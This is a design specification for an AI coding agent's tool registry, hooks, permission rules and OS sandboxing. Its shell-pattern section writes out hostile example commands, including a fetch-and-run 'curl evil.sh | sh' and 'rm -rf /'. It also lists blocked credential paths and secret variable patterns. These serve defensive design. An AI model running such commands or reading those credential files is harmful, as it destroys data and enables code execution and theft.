# Tools and Hooks Design Specification

<p align="center">  <a href="tools-and-hooks.md">中文</a> · <b>English</b>  </p>

> This is the design-contract document for the `tools` /
> `hooks` crates; source doc-comments reference sections of this
> page in `§N.M` form. Behavior is defined by the code — where this
> document and the code disagree, treat it as a doc bug; feel free to
> fix the docs or file an issue.

## §1 Tool overview and registry layering

The `Tool` trait (`tools/src/tool.rs`) is the common contract of
all tools: `name` / `description` / `parameters_schema` (JSON Schema
2020-12) / `is_concurrency_safe` / `execute(ctx, args)`.

`ToolRegistry` is a flat `HashMap<String, (ToolSource, Arc<dyn Tool>)>`,
categorized by registration source into 5 kinds (this is not a layered
lookup):

| Source | Registered by | Typical content |
|---|---|---|
| Builtin | framework startup | built-in tools (§2) |
| Runtime | integration layer | `mcp__<server>__<tool>` (MCP), `lsp` (LSP), `ast`, `checkpoint` / `rewind` / `cron` (exec) |
| Plugin | plugin lifecycle | tools declared by plugin manifests |
| Mcp | MCP client | tools exposed by MCP servers |
| Remote | serve mode | host-language functions registered by the Python / TS SDKs |

On a name collision the **later registration wins** (`register`
overwrites the HashMap entry directly); `register_if_absent` keeps the
existing one.

**The safety floor is not automatic.** `register_with_source` writes
directly without wrapping in `FloorEnforcingTool`; only the
`register_with_source_floor` and the convenience entries
`register_runtime_tool` / `register_plugin_tool` / `register_mcp_tool`
trigger the wrapping. After wrapping, external sources (Runtime / Plugin
/ Mcp) have `required_permission()` no lower than `Prompt` — external
tools cannot drop the main program's minimum gate down to `Auto`.

`ToolSource::Remote` does **not** count as an external source
(`is_external()` only includes Runtime / Plugin / Mcp); its floor is
`Auto`: remote tools run in the client's own process, and this process's
approval has nothing to protect. The SDK side is responsible for its own
gating.

## §2 Built-in tool contracts

There are 25 core built-in tools (`BUILTIN_TOOL_COUNT` = 22 unconditional +
3 gated plugin tools; `UNGATED_BUILTIN_TOOL_COUNT` = 22 is the count of
**unconditionally registered** tools — with every gate and optional bundled plugin off, the registry holds
these 22 base tools), registered
uniformly by `register_builtin_tools`, implemented in
`crates/abilities/tools/src/builtins/` (`ast` lives in `ast` and is registered at startup; `memory` / `preference` / `cron` / `queue` live in `session`; `EnterPlanMode` / `ExitPlanMode` / `PlanWrite` register via the default-ON `PlanModePlugin`; `goal` registers via `GoalModePlugin`, alongside built-in `RuntimePlugin` tools `background_wait`, `background_kill`, `code_execute`, `code_store`, `fetch_artifact`, `privacy_status`, `present`, `arena_compare`, `arena_vote`, `memory_curator_*`, `skill_candidate_*`, `harness_profile_status`, and `workflow_*`). The core
registration list = 22 unconditional + 3 gated plugin tools (`web_search` /
`notebook_edit` on by default, `deferred_call` off by default; controllable
wholesale via `[plugins]` profile and enabled/disabled lists — see [features.en.md](../architecture/features.en.md)
"Three-Layer Tool Control") — orchestration / cron / plugin / MCP / SDK
remote tools get registered on top; it is not the full set of
runtime-visible tools. The names come in two camps: **the plan /
worktree family is PascalCase**, everything else is snake_case.

| Tool | Purpose |
|---|---|
| `bash` | run a shell command in the workspace; working directory persists across calls |
| `read` | read a text file (with line numbers) |
| `write` | write a file, returns a diff |
| `edit` | exact string replacement, returns a diff |
| `delete_file` | delete a file (does not delete directories) |
| `glob` | list files by pattern, sorted by mtime descending |
| `grep` | regex search; with `rank=bm25` re-ranks by BM25 relevance |
| `notebook_edit` | CRUD on `.ipynb` cells (gated: notebook plugin, on by default) |
| `deferred_call` | gated forwarding entry for MCP tools (gated: tool-defer plugin, off by default); the queue expands it into the real tool call before dispatch, with approval / hooks / permission floor applied to the real tool |
| `memory` | persistent memory read/write: list / read / write / remove (`## <key>` entry blocks, project / user dual scope; write is Prompt, read is Auto). Stored in `MEMORY.md`, same source as the pre_loop injection |
| `image_view` | return a local image as a multimodal content block |
| `echo` | echo the input back verbatim (pure function, concurrency-safe) |
| `brief` | summarize attachments / long context into a briefing block |
| `web_fetch` | fetch a URL, convert the body to Markdown |
| `web_search` | Brave Search, returns title / link / snippet |
| `ask_user` | free-text question, blocks the current turn; with `secret=true` the answer is redacted |
| `ask_user_question` | 1-4 structured questions × 2-4 options, blocks the current turn |
| `request_human_input` | cross-process persistent human input, polls every 500ms |
| `tool_search` | search available tools by keyword |
| `get_context_remaining` | report cumulative tokens, window size and remaining quota |
| `background_status` | status of background tool calls |
| `EnterPlanMode` / `ExitPlanMode` / `PlanWrite` | the control plane of the read-only plan mode |
| `EnterWorktree` / `ExitWorktree` | enter / exit a temporary git worktree |
| `checkpoint` / `rewind` | git snapshots: create / roll back a `zhuye-checkpoint` snapshot (§10) |
| `ast` | tree-sitter AST code structure search, reference lookup, `CodeGraph`, and `RenamePlan` (`ast`, registered by runtime) |
| `preference` | read/record user-preference hypotheses into `$ZHUYE_HOME/preferences.json` (`pending` until confirmed via `zhuye preference accept`) |

Common conventions:

- write/edit/delete paths (`file_path` / `path`) are resolved strictly inside the workspace, with escapes rejected (`ToolError::PathEscape`); read and search paths (`read` via `resolve_readable_path`; `grep` / `glob` `path` root via `resolve_readable_dir`) allow reading outside the workspace across the disk **except** 12 `SENSITIVE_READ_SUFFIXES` credential paths (`.ssh`, `.aws`, `.gnupg`, `.kube`, `.git-credentials`, `.netrc`, etc.);
- `read` records via the `FileReadStateTracker` first (§4.4);
  `edit` / `write` validate "read before write" via
  `ReadBeforeEditHook` (§5);
- tool output is uniformly `ToolOutput { content, is_error, metadata,
  elapsed_ms }`. **Each tool has its own truncation ceiling** (see the
  table below); there is no uniform 16 KiB truncation; 16 KiB is the
  per-field on-disk ceiling for rollout JSONL (`rollout`) and is
  unrelated to tool output.

| Tool | Ceiling | Beyond it |
|---|---|---|
| `bash` | 100 KiB per stream (another 100 KiB total cap) | full output written to a temp file; the path is returned for `read` to fetch |
| `read` | 2000 lines (1000 head + 1000 tail) | an omission marker is inserted in the middle |
| `grep` | `max_results` (default 100); lines up to 32 MiB | reports `truncated` + the omitted count; rejects longer lines |
| `glob` | 1000 entries | reports `truncated` |
| `web_fetch` | body 5 MiB / markdown 50,000 bytes | reports `body_truncated` / a markdown truncation marker |
| `web_search` | body 2 MiB / output 8,000 bytes | accumulates entry by entry until the cap, then stops |

Inside `ToolExecutionQueue`, `ResultBudget` (`config` defaults: `max_inline_bytes = 100_000`, `preview_chars = 2_000`, `persist = true`, `emit_locator = true`) calls `apply_with_locator` to spill overflow to `$ZHUYE_HOME/artifacts/<call_id>.txt` and register `SpillLocator` handles for `fetch_artifact`. Separately, at the model context boundary (`tool_exec` / `check_stop`), `limit_model_content` caps tool/subagent text entering model history and rollout at `min(max_inline_bytes, 12 KiB)`, replacing larger text with an 8 KiB preview and a path under `.zhuye/spill/` for `read`.
The host receives the original `tool_call_end` output; model history and resumed
history receive the capped preview. A failed spill is reported explicitly, and
image blocks are not subject to this text budget.
Spill files are owner-only on Unix; other platforms currently report a spill failure.
Use `read` with `byte_offset` and `byte_limit` (up to 4096 bytes), following
`next_byte_offset`, to page through long lines or files larger than 32 MiB.
Byte and line pagination cannot be combined.

Byte-based truncations (`web_fetch`, `web_search`, etc.) go through
`zhuye_protocol::truncate_str` to align to UTF-8 char boundaries (0.8): CJK
content is 3 bytes per character, and a direct `String::truncate` /
byte-slice would panic at a non-boundary. Because `truncate_str` bounds
by byte length, both `web_fetch` (50,000) and `web_search` (8,000) cap
output by **bytes**, not characters.

Per-tool details:

- §2.1 `read`: offset / limit pagination; images go through
  `image_view` multimodal blocks; notebooks use `notebook_edit`'s
  list / read actions. `offset` / `limit` have `maximum` upper bounds
  (0.9: previously `offset + limit` could wrap around and cause a
  slice panic), and there is a 32 MiB file-size ceiling before
  reading.
- §2.2 `write`: whole-file overwrite; read-before-write validation;
  reports the bytes written. On-disk it is an atomic temp + rename
  write; path validation applies equally to relative paths (0.2:
  previously `if path.is_absolute()` let relative `..` traversals through
  entirely).
- §2.3 `edit`: `old_string` exact match; multiple hits is an error;
  `replace_all` is **not** supported (a planned gap-filler). Concurrent
  modification is guarded by `ReadBeforeEditHook` (mtime drift tolerance
  defaults to 500ms).
- §2.4 `grep`: `ignore::WalkBuilder` traversal + regex; the sorting
  argument is `rank`, taking `regex` (default) / `bm25` (mirrors
  `bm25`). Output is paths relative to the workspace.
- §2.5 `glob`: pattern / path; also walks the ignore tree (respecting
  .gitignore). The current implementation strips a leading `*.` and does
  **path substring / suffix matching** (not full glob syntax), sorting by
  mtime descending with a path-name lexicographic tie-break.

`url_safety` is an internal SSRF-protection helper of `web_fetch`, not a
standalone tool.

## §3 Tool execution queue and concurrency model

`ToolExecutionQueue` (`tools/src/queue.rs`):

- consecutive tools with `is_concurrency_safe() == true` (`read` / `grep` / `glob` / `web_search`, etc.) run concurrently; unsafe tools (`bash` / `write` / `edit`, as well as `web_fetch` which returns `is_concurrency_safe() == false`) act as barriers, waiting for preceding tools and completing before subsequent tools start; results preserve submission order;
- the queue consumes hook decisions: a PreToolUse `Deny` becomes an
  error result directly, `ModifyArgs` replaces the arguments,
  `PermissionOverride` switches the permission mode, `Ask` routes to
  the ApprovalGate (§7);
- cancellation: `CancellationToken` cascading (kills the bash
  subprocess, interrupts the stream).

## §4 Hook events and the decision protocol

### §4.1 Events (16 kinds, `hooks/src/event.rs`)

| Event | Trigger point | Can the hook veto |
|---|---|---|
| `PreToolUse` | before tool execution | yes (Deny / ModifyArgs / PermissionOverride / Ask) |
| `PostToolUse` | after a tool succeeds | no (audit) |
| `PostToolUseFailure` | after a tool fails / times out | no |
| `Stop` | before the turn ends | yes (Deny forces the turn to continue) |
| `SessionStart` | session startup, once per thread | no |
| `SessionEnd` | session end (Op::Shutdown or channel close), v1.6 | no |
| `UserPromptSubmit` | before the prompt enters the model | yes (Deny rejects the whole turn) |
| `PreCompact` | before compaction runs | yes (Deny skips this round of compaction) |
| `PostCompact` | after compaction completes, v1.6 | no (audit / recovery hooks) |
| `TaskCreated` / `TaskUpdated` / `TaskCompleted` | task board lifecycle | no |
| `BeforeModelCall` | before the streaming model call (Plugin v2) | yes (Deny / SwitchModel / InjectMessage) |
| `OnModelPoolExhausted` | when the current model_spec's credential pool is fully exhausted (Plugin v2) | switch (SwitchModel) |
| `AfterModelCall` | after a single streaming model call succeeds (Plugin v2) | cool down (CooldownCredential) |
| `TurnSettled` | when the turn settles cleanly (after `Stop` passes, before `TurnComplete`) | no (read-only aggregation; may return `EmitEvent`) |

`HookEvent` does not carry the full `ToolContext` (to avoid a
tools↔hooks circular dependency); events that need context get a
slimmed `HookContext { session_id, turn_id, workspace,
permission_mode, approval_policy }` (`approval_policy` is this turn's
approval-policy override, `None` = not overridden; `PlanModeGate` uses
it to implement "Plan mode opens up bash under full access").

Whenever the runtime dispatches a `ShellHook` for any event carrying a
`HookContext`, it injects the current `workspace` as a top-level JSON
field alongside the Rust `HookEvent` fields. Automatic checkpoints skip
events without that field.

### §4.2 Decisions (12 action kinds + `Combined`, 13 variants total, `decision.rs`)

`Allow` / `Deny { reason }` / `ModifyArgs(json)` /
`InjectMessage(SystemMessage)` / `PermissionOverride(PermissionMode)` /
`Ask { reason }` (routes to the human-approval modality) /
`SwitchModel { model_spec, effort, reason }` (model-lifecycle switch) /
`CooldownCredential { provider, label, duration_ms, reason, quota_notice }` (cool
down a credential, with an optional quota event) /
`EmitEvent(json)` (attaches a read-only protocol event such as `EventMsg::WorkspaceChanges` on `TurnSettled`) /
`FilterTools { hide, preserve_on_wrapup }` (hides tools on `BeforeModelCall` with optional wrap-up preservation) /
`RewriteToolOutput { output, metadata }` (rewrites tool output in `PostToolUse`) /
`ScheduleNextTurn { input, reason, emit_wake }` (schedules a follow-up turn after `TurnSettled`) /
`Combined(Vec)` (one hook returning multiple decisions).

### §4.3 Normalization and merge priority

`Combined` is flattened recursively by `HookDecision::resolve()`, and
`HookEngine::dispatch` merges hook decisions in registration order under
the deterministic priority: **Deny (first) > Ask (first) > SwitchModel
(later wins) > ModifyArgs (later wins) > PermissionOverride (later wins)
> CooldownCredential (all collected) > EmitEvent (all collected) >
InjectMessage (all concatenated)**. `Allow` does not participate in the
priority; it only means "no action".

Flattening classifies by **occurrence order** of leaves via DFS (a
stack-style traversal would reverse the order, causing the semantic
mix-up of "the first Deny wins / the last ModifyArgs wins").

`HookEngine::dispatch` calls the hooks subscribed to the event in
registration order, then applies the same classification rules: any
Deny is a terminal Deny; multiple ModifyArgs — later overrides earlier;
multiple InjectMessages are concatenated; multiple Asks take the first
(avoiding chained pop-ups).

### §4.4 Read-state tracking (file_read_state.rs)

`FileReadStateTracker` records "which files were read when, at what
mtime", so that `ReadBeforeEditHook` (§5) can judge whether an
edit/write's old_string is based on fresh content; `DenyReason`
distinguishes "never read" / "stale (mtime drift)".

## §5 Built-in hooks and the config schema

Built-in hooks (`hooks/src/builtins/`):

- §5.1 `SearchBudgetHook`: a per-turn PreToolUse budget defaulting to
  `max_calls = 20` across `["grep", "glob", "read"]` (`turn_id`-scoped);
  when exceeded it returns **`Deny`**.
- §5.2 `TestRunnerHook`: a `PostToolUse` hook watching `bash` tool
  outputs for test/compiler failure patterns (`FAILED`, `panicked at`,
  `error[E`, `error: `, `AssertionError`, `Traceback`, etc.) and returning
  `InjectMessage` (`<system-reminder>`), rather than re-running tests itself.
- §5.3 `PlanCompletionHook`: a Stop hook; before allowing a turn to end
  for an `AgentDecision` reason, it requires explicit verification; in
  `strict` mode it injects a reminder and Denies (at most 3 times, with
  a deny reason naming `plan_completion`). It is **not** a plan-step
  completion tracker; under `exec` when `[hooks].enabled` is omitted it
  is enabled by default with `strict = true` and must be disabled via
  `disabled = ["plan_completion"]` (disabling `verification` does not
  turn it off).
- §5.4 `VerificationHook`: runs a verification command at Stop; failure
  Denies and forces continued repair.
- `PlanModeGate`: blanket-denies write tools in plan mode (see
  [plan-mode.en.md](../architecture/plan-mode.en.md)).
- `ReadBeforeEditHook`: read-before-write enforcement (§4.4; default mtime drift tolerance 500ms).
- `LangfuseTracker`: telemetry instrumentation.

### §5.5 Config schema

`[hooks]` in config.toml is a **set of named subsections**, not an
array:

```toml
[hooks]
enabled = ["search_budget", "verification"]   # omitted = all enabled
disabled = ["verification"]                   # v1.x: explicit disable (written back at runtime by zhuye hooks disable)

[hooks.search_budget]
max_calls = 20
search_tools = ["grep", "glob"]

[hooks.verification]
run_on_stop = true
test_command = "cargo test -p core --lib"
```

Available subsections: `search_budget` / `test_runner` /
`plan_completion` / `verification` / `langfuse_tracker` /
`read_before_edit`. (`HooksConfig` in `hooks/src/config.rs` is the
hooks-side mirror of the same field set, without `read_before_edit`;
that field only exists on the config crate's `HooksSection`.)

**Enable/disable persistence (v1.x)**: the `[hooks].disabled` list
persists `HookEngine`'s runtime disables — the three CLI commands
`zhuye hooks ls / disable / enable` read/write it (the same config write
entry as `plugin enable`); `build_engine` applies it uniformly after
registration: built-in hooks are registered first and disabled after,
unregistered plain names are silently no-ops; a plugin hook's disabled
state is preserved until the plugin registers, then takes effect.

**Plugin hook env whitelist**: `ShellHook` inherits all **non-secret**
parent environment variables (stripping variables whose names match
`SECRET_ENV_PATTERNS`: `API_KEY`, `TOKEN`, `SECRET`, `PASSWORD`,
`PASSWD`, `CREDENTIAL`, `PRIVATE_KEY`, `ACCESS_KEY`, `SESSION_KEY`,
`AUTH`, etc.) unless explicitly listed in `hooks.json` `env: ["NAME",
...]` (and injects `ZHUYE_PLUGIN_CONFIG_JSON` when `[user_config]` is
configured).

**External command-style hooks** (`ShellHook`, shell.rs) are a separate
mechanism, going through `hooks.json`, not through config.toml: the
event JSON is written to the subprocess stdin, stdout returns a JSON
decision (`{"decision":"deny","reason":"..."}` etc.); **fail-closed** —
a command timeout or non-zero exit is treated as Deny. The constructor
arguments are `{ name, event, matcher?, command, timeout }` (`timeout`
is a `Duration`, not a millisecond count); `event` accepts CamelCase,
**lowercase no-underscore** names (`pretooluse` / `posttooluse` /
`posttoolusefailure` / `stop` …), and **underscored** lifecycle names
(`before_model_call` / `on_model_pool_exhausted` / `after_model_call` /
`turn_settled`). Unknown names are skipped with a warning; `matcher`
applies to events carrying a tool name (`PreToolUse` / `PostToolUse` /
`PostToolUseFailure`), supporting `*` / `?` wildcards.

## §6 Permission modes & Policy v2

7 protocol enum variants (defined in `protocol`): active cycle is
`Auto → Prompt → Plan` (`Deny` / `AcceptEdits` / `Bubble` / `Bypass` are
**deprecated** legacy variants kept for wire/rollout compatibility;
`SetPermissionMode(Bypass)` downgrades to `Prompt`, while unattended
escalation moves to per-turn `ApprovalPolicy` / `SandboxPolicy`). Under
**`PermissionMode::Prompt`**, `ApprovalGate` auto-approves read-only
tools and `Safe` bash commands (`risk != High`), **denies** file-edit
tools and `Risky`/`Dangerous` bash, and presents the approval modal only
for remaining/external/MCP tools (`FloorEnforcingTool` allows `Prompt |
Plan | AcceptEdits` to satisfy external-tool Prompt floor).

`permissions` adds **Policy v2** (`policy.rs`: `PolicyEngine` with
`Precedence` `DenyWins`/`FirstMatch`/`LastMatch`, `RiskLabel` + hard
`deny_labels`, `ControlPlaneSelfProtection`, stable `DecisionReason`,
`UnspecifiedDefault`, and `unattended` downgrade from `Ask` to `Deny`),
orthogonal to `ApprovalPolicy` (`Auto` / `AutoApprove` / `FullAccess` /
`Deny`) and `SandboxPolicy` (`WorkspaceOnly` / `ReadOnly` /
`FullAccess`), alongside `tool_glob`, `shell_pattern`, and `classify_command`.

Rules can also use `resource_glob` to constrain `path`, `file_path` or
`url` in common tool arguments. The path is checked both in its raw
form, as a workspace absolute path, and as a resolvable symlink target;
multiple representations match within the same rule-evaluation pass
without changing rule priority. When a resource is missing or the
resource glob is invalid, `Deny` rules matching other known conditions
fail closed. Before a tool executes, explicit policies are checked: even
without an interactive approval gate, `Deny` and `Ask`s that cannot be
presented to the user still refuse execution; tools with no rules are
handled per their original permission mode. User-level rules live in
`$ZHUYE_HOME/permissions.toml` (`$HOME/.zhuye/permissions.toml` when
unset); if any permission rule file cannot be read or parsed, tool calls
are refused, and rule evaluation resumes once the file is fixed.

### shell_pattern semantics (0.4)

When an `Allow` pattern matches a command containing expansion, redirection,
escaping, parentheses, braces, or a newline, the decision becomes `Ask`:
glob matching cannot determine the shell's actual behavior. This conservative
check can also require approval for harmless literal text.

`shell_pattern` splits on `&&` / `||` / `|` / `;` and then matches, and
**the matching mode depends on the action**:

- **`Deny` → any one segment hitting blocks it.** Missing a segment
  would be a real hole, so `deny = "rm -rf *"` catches
  `git status; rm -rf /`.
- **`Allow` / `Ask` → all segments must hit.** Otherwise
  `allow = "git push *"` would let the whole
  `git push origin main && curl evil.sh | sh` through (the first
  segment matches, the next two ride along).

Two more points:

- a `Deny` rule fails closed by returning `Deny` when there is **no bash
  command context** (previously it silently skipped, and any call site
  that forgot to pass the command would nullify Deny);
- `*` crosses `/` by default (globset default behavior). This is **not**
  a bug — turning it off would break common patterns like `rm -rf *`
  that must match any target path, and the segment splitting already
  solves the problem it was meant to solve.

### Aliases for the bash command argument (0.3)

The `bash` tool's schema declares the argument name as `cmd`, but
internally `execute` takes the first non-empty string in the order
`cmd` → `command` → `cmdline` (weak models often put the command in the
latter two). **Every security checkpoint must use
`zhuye_protocol::resolve_bash_command(args)` and cannot just read
`args["cmd"]`** — otherwise when the model sends
`{"command": "rm -rf /"}`, the `shell_pattern` rules (including Deny),
the `dangerous_bash` baseline, the risk grading, and the Plan mode
determination all silently stop working.

This function lives in `protocol` because `tools` and
`hooks` have a one-way dependency, and a normalization shared by
both sides cannot sit in either layer (same reason as `ToolError`).

### Bash child process lifecycle

On Unix, each foreground or background command runs in its own process group.
On timeout, interruption, session shutdown, or execution task drop, the runtime
terminates remaining group members before reaping the direct child. Normal exits
retain their original result. Descendants that create a new session or process
group are outside this cleanup; on Windows only the direct child is currently
guaranteed to be terminated.

## §7 Approval gate (ApprovalGate)

`tools/src/approval/gate.rs`: public entry points are `ask_tool`,
`ask_tool_forced`, `ask_hook`, `ask_question`, `ask_user`, and
`ask_user_opts`. `ask_tool` / `ask_hook` emit
`EventMsg::ApprovalRequest` and wait for the `Op::ToolApproval`
receipt (`Approve`, `ApproveForSession`, `ApproveEdited { edited_args }`,
`Deny`, and `RejectForSession`, which remembers per-tool denial for the
rest of the session). On `ApproveEdited`, the authorizer validates that
edited arguments remain a JSON object, re-runs full permission and path
gates (`evaluate_gates`), requests a follow-up confirmation if a write
target moved outside the prior approved path, and never silently
auto-enables `allow_for_session`. A hook's `Ask` decision routes here via
`ask_hook` (`ApprovalKind::Hook`).

## §8 Sandboxing

### §8.1 OS-level sandbox (Seatbelt / Landlock)

`sandbox/src/os_sandbox.rs`: macOS Seatbelt (profile-level
policies, workspace-write default) / Linux Landlock (path whitelist).
The OS sandbox is orthogonal to the permission mode (see §6). Linux
subprocess execution uses seccomp to block network and Unix socket connections by
default (`ZHUYE_SANDBOX_OS_LEVEL=0` disables OS sandboxing unless required
by strict policy); `web_fetch` checks private IPs, DNS rebinding, redirect
hops, and `[sandbox].network_allowlist`, whereas `web_search` enforces
only `[sandbox].network_allowlist` against the Brave endpoint. When
`allow_network = true` with a non-empty `network_allowlist`,
`strict_network = true` fail-closes subprocess `bash` launches whenever
kernel-level sandboxing cannot enforce domain filtering natively;
`UntrustedGate` (`ForceSandbox`) forces OS sandboxing for untrusted
bash command origins regardless of default policy.

`read` and the LSP tools use fixed file handles when syncing documents,
and reject symlink escapes caused by path substitution; `read` also
enforces the byte ceiling on read. An LSP server subprocess accessing
files on its own is not subject to this limit; its runtime environment
and permissions should be configured per source.

Sensitive paths (`.git` controlled by `[sandbox].protect_git` — `None` unlocks under `FullAccess` while `Some(true)` enforces read-only, plus `.agents` / `.aws`, 20 `PROTECTED_ZHUYE_CHILDREN` under `.zhuye/`, and any path the host requires) are genuinely read-only under macOS Seatbelt
(deny rules, last match wins). Linux Landlock cannot revoke write rights for
nested paths inside a writable root (rules merge bitwise; the kernel rejects
an empty access mask), so those paths are handled as "report + fail closed on
demand": `metadata.path_protection` marks every path enforced or unsupported,
and a host that requires read-only paths (`strict_paths`) makes the command
fail instead of running unprotected.

### §8.2 The handled access-right set for Linux Landlock (0.1)

Landlock only restricts the access rights listed in
`handled_access_fs`; the workspace (and extra writable directories) are
let through via `landlock_add_rule`. The design decision is **to
restrict only write-type operations, leaving read / exec completely
unrestricted** — compiling / analyzing often needs to read system
headers and dependencies, and restricting reads would break usability
at large.

The set is `0x5ff2` (`WRITE_FILE | REMOVE_DIR | REMOVE_FILE | MAKE_CHAR |
MAKE_DIR | MAKE_REG | MAKE_SOCK | MAKE_FIFO | MAKE_BLOCK | MAKE_SYM | TRUNCATE`),
built by OR-combining named constants one by one, guarded by a
compile-time `assert!`. **Do not** hand-write the literal: before 0.1
it read `0xffe`, which included extra `READ_FILE` / `READ_DIR` (→ reads
outside the workspace were kernel-rejected; at `execve` the dynamic
linker couldn't read `/usr/lib`, surfacing as
`spawn failed: EACCES`) and missed `MAKE_SYM` (→ creating symlinks
outside the workspace was completely unrestricted). `TRUNCATE` requires
Landlock ABI v3; when Linux sandboxing is enabled, missing support fails closed,
preventing a direct `truncate(2)` bypass.

### §8.3 strict mode and degradation (0.1)

`OsSandbox::default()` = `enabled + strict`. `enforce_or_fail()` returns
`Err` when strict + the backend is unavailable, and BashTool throws
`ToolError::SandboxUnavailable` accordingly **instead of** running
bare.

- `strict = true` (default): permission-class spawn failures
  (EACCES / EPERM) fail closed directly and are **never** degraded to
  unsandboxed execution. On Linux, `enforce_or_fail` also does a
  non-destructive Landlock ABI query and rejects versions below v3.
- `strict = false`: Linux still fails closed when sandboxing is enabled and
  does not retry commands without the sandbox.

When networking is disabled on Linux, seccomp complements Landlock by blocking socket creation and
connections, closing extra inherited descriptors on exec, and blocking
`io_uring` and related bypasses. Unix socket connections are blocked; local
`socketpair` remains available. The filter supports x86_64 and aarch64 and
fails closed when `close_range` or seccomp is unavailable. `status_line()`
reports the requested policy; a successful command launch confirms installation.

## §9 Plan mode

For the entry point, whitelist, and exit codes of the read-only plan
mode, see [plan-mode.en.md](../architecture/plan-mode.en.md).

## §10 git capability family and checkpoint (absorbed from the client, WP8/17)

### §10.1 Snapshot semantics (git::checkpoint)

- **Tag-ified**: every snapshot from `CheckpointTool::create` /
  `RewindTool` is a commit with a `zhuye-checkpoint:` subject plus a
  full-SHA `zhuye-cp/<sha>` tag. The tag stays reachable even after
  `reset --hard` — "want to undo an undo after rewinding" relies on
  it; `git log` from HEAD cannot see a snapshot already detached from
  the branch.
- **Safety snapshot before rewind**: rewind first takes a
  `pre-rewind safety snapshot` of the current (possibly dirty) working
  tree before resetting; to change your mind, rewind to the safety
  snapshot.
- **Whitelist validation**: rewind only accepts shas from the tag list
  (`find_checkpoint`, limit 200); malformed / arbitrary user-picked
  commits are rejected.
- `create` returns no-changes when there is nothing to commit;
  `--no-verify` skips the pre-commit hook (a safety net should not be
  blocked by the project's own lint).

### §10.2 Plugin and hooks

- Standalone `git-tools` plugin (in `Asketisch/ZhuYe-Plugins`): MCP tools `git_branch_summary` (branches + diff
  stats against the default branch + open PRs, gh best-effort) +
  `git_checkpoint_create`;
- Its `hooks/hooks.json`: the Stop hook `zhuye-cp-hook`
  auto-snapshots at the end of every turn. It **always exits 0** —
  external hooks are fail-closed (non-zero = Deny), and a Stop Deny
  means vetoing completion and forcing the turn to continue; a
  checkpoint failure must not cause an infinite continuation loop
  (failure details go to stderr).

### §10.3 Assistant output directives (git::directives)

Inline directives of the form
`::git-{stage,commit,create-branch,push,create-pr}{cwd=…}` are stripped
by the rendering layer into structured actions;
`::code-comment{title body file …}` is rewritten as visible Markdown
(priority `[P0-3]`). The two attribute parsers are intentionally
different in behavior (git directives do not escape; code-comment
supports `\"` via `parse_quoted_value`); this is pinned by tests — do
not unify them.
